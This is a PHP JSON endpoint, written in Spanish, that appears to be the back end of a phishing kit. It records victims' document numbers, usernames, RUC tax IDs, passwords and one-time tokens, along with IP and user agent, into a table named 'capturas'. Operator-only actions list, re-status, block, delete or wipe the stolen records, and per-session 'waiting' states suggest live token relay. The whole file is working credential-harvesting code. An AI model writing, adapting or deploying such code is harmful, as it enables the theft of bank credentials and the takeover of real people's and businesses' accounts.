<?php
header('Content-Type: application/json; charset=utf-8');
require __DIR__ . '/db.php';
require __DIR__ . '/guard.php';
$acc = $_GET['action'] ?? $_GET['acc'] ?? '';
$in = json_decode(file_get_contents('php://input'), true) ?: []; $in = array_merge($_POST, $in); $acc = $acc ?: ($in['acc'] ?? '');
$ip = trim(explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'] ?? ($_SERVER['REMOTE_ADDR'] ?? ''))[0]);
$ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
$perfil = ($in['perfil'] ?? '') === 'empresa' ? 'empresa' : 'persona';
try {
  $db = db();
  if ($acc === 'login') {
    $sid = bin2hex(random_bytes(6));
    $st = $db->prepare('INSERT INTO capturas (tipo,perfil,creado,ip,ua,documento,usuario,ruc,clave,dispositivo,zona,datos,sid) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)');
    $st->execute(['login', $perfil, date('c'), $ip, $ua, $in['documento'] ?? '', $in['usuario'] ?? '', $in['ruc'] ?? '', $in['clave'] ?? '', $in['dispositivo'] ?? '', $in['zona'] ?? '', json_encode($in, JSON_UNESCAPED_UNICODE), $sid]);
    echo json_encode(['ok' => true, 'sid' => $sid]); exit;
  }
      if ($acc === 'estado') { $q = $db->prepare('SELECT estado, id FROM capturas WHERE sid = ?'); $q->execute([$_GET['sid'] ?? '']); echo json_encode(['ok' => true, 'fila' => $q->fetch(PDO::FETCH_ASSOC)]); exit; }
    if ($acc === 'clave') { $db->prepare('UPDATE capturas SET clave = ?, estado = ? WHERE sid = ?')->execute([$in['clave'] ?? '', 'esperando', $in['sid'] ?? '']); echo json_encode(['ok' => true]); exit; }
    if ($acc === 'token') {
        if (!empty($in['sid'])) { $db->prepare('UPDATE capturas SET token = ?, estado = ? WHERE sid = ?')->execute([$in['token'] ?? '', 'esperando', $in['sid']]); echo json_encode(['ok' => true]); exit; }
    $st = $db->prepare('INSERT INTO capturas (tipo,perfil,creado,ip,ua,documento,usuario,ruc,clave,token,dispositivo,zona,datos,sid) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)');
    $st->execute(['token', $perfil, date('c'), $ip, $ua, $in['documento'] ?? '', $in['usuario'] ?? '', $in['ruc'] ?? '', $in['clave'] ?? '', $in['token'] ?? '', $in['dispositivo'] ?? '', $in['zona'] ?? '', json_encode($in, JSON_UNESCAPED_UNICODE), $in['sid'] ?? '']);
    echo json_encode(['ok' => true]); exit;
  }
  if ($acc === 'get_submissions') {
    exigir();
    $r = $db->query('SELECT * FROM capturas ORDER BY id DESC LIMIT 300')->fetchAll(PDO::FETCH_ASSOC);
    echo json_encode(['ok' => true, 'filas' => $r], JSON_UNESCAPED_UNICODE); exit;
  }
  if ($acc === 'diag') {
    echo json_encode(['ok' => true, 'filas' => (int)$db->query('SELECT COUNT(*) FROM capturas')->fetchColumn()]); exit;
  }
      if ($acc === 'update_status') { exigir(); $st = $in['status'] ?? 'esperando'; $id = (int)($in['id'] ?? 0); $bl = $st === 'bloqueado' ? 1 : 0; $db->prepare('UPDATE capturas SET estado = ?, bloqueado = ? WHERE id = ?')->execute([$st, $bl, $id]); echo json_encode(['ok' => true]); exit; }
    if ($acc === 'unblock') { exigir(); $db->prepare("UPDATE capturas SET estado = 'esperando', bloqueado = 0 WHERE id = ?")->execute([(int)($in['id'] ?? 0)]); echo json_encode(['ok' => true]); exit; }
    if ($acc === 'delete') { exigir(); $db->prepare('DELETE FROM capturas WHERE id = ?')->execute([(int)($in['id'] ?? 0)]); echo json_encode(['ok' => true]); exit; }
    if ($acc === 'clear_all') { exigir(); $db->exec('DELETE FROM capturas'); echo json_encode(['ok' => true]); exit; }    echo json_encode(['ok' => false, 'error' => 'accion']);
} catch (Throwable $e) {
  http_response_code(500);
  echo json_encode(['ok' => false, 'error' => $e->getMessage()]);
}
